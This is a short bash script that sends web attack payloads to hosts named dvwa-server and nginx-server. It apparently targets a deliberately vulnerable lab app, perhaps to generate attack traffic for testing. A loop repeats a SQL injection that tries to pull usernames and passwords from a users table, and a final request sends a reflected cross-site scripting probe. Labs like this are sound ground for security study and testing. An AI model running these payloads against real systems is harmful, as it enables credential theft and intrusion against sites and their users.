#!/bin/bash
for i in {1..10}; do
  curl -s "http://dvwa-server/?id=+OR+1=1--+UNION+SELECT+username,password+FROM+users--" -o /dev/null
done
curl -v "http://nginx-server/?q=<script>alert(1)</script>"
